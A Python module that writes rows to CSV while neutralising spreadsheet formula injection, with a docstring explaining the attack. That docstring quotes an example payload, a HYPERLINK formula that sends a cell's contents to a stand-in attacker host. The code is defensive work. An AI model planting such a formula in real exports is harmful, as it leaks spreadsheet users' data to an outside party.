"""Write failing rows to CSV without creating a spreadsheet attack.

If a cell starts with ``=``, ``+``, ``-`` or ``@``, Excel, LibreOffice and
Google Sheets treat it as a formula. A value such as
``=HYPERLINK("http://evil.example/?"&A1, "click")`` sitting in the data would
then *run* when someone opens the export, and could leak other cells or start
a program (this is called CSV or formula injection). The data being checked is
by definition not trusted, so every exported text cell that starts with one of
those characters (or with a tab or carriage return, which some spreadsheets
skip over) gets a leading apostrophe. The spreadsheet then shows it as plain
text. Plain numbers such as ``-12.5`` are left alone so they stay numbers.
"""

from __future__ import annotations

import csv
import io
import re

FORMULA_STARTS = ("=", "+", "-", "@", "\t", "\r")
_PLAIN_NUMBER = re.compile(r"[+-]?(?:\d+\.?\d*|\.\d+)(?:[eE][+-]?\d+)?")


def neutralise(cell: object) -> object:
    """Return ``cell`` made safe to open in a spreadsheet."""
    if isinstance(cell, bytes):
        return f"<blob {len(cell)} bytes>"
    if not isinstance(cell, str) or not cell:
        return cell
    if cell.startswith(FORMULA_STARTS) and not _PLAIN_NUMBER.fullmatch(cell):
        return "'" + cell
    return cell


def rows_to_csv(columns: list[str], rows: list) -> str:
    """CSV text (CRLF line ends, as RFC 4180 says) with every cell neutralised."""
    buffer = io.StringIO()
    writer = csv.writer(buffer, lineterminator="\r\n")
    writer.writerow([neutralise(c) for c in columns])
    for row in rows:
        writer.writerow([neutralise(c) for c in row])
    return buffer.getvalue()
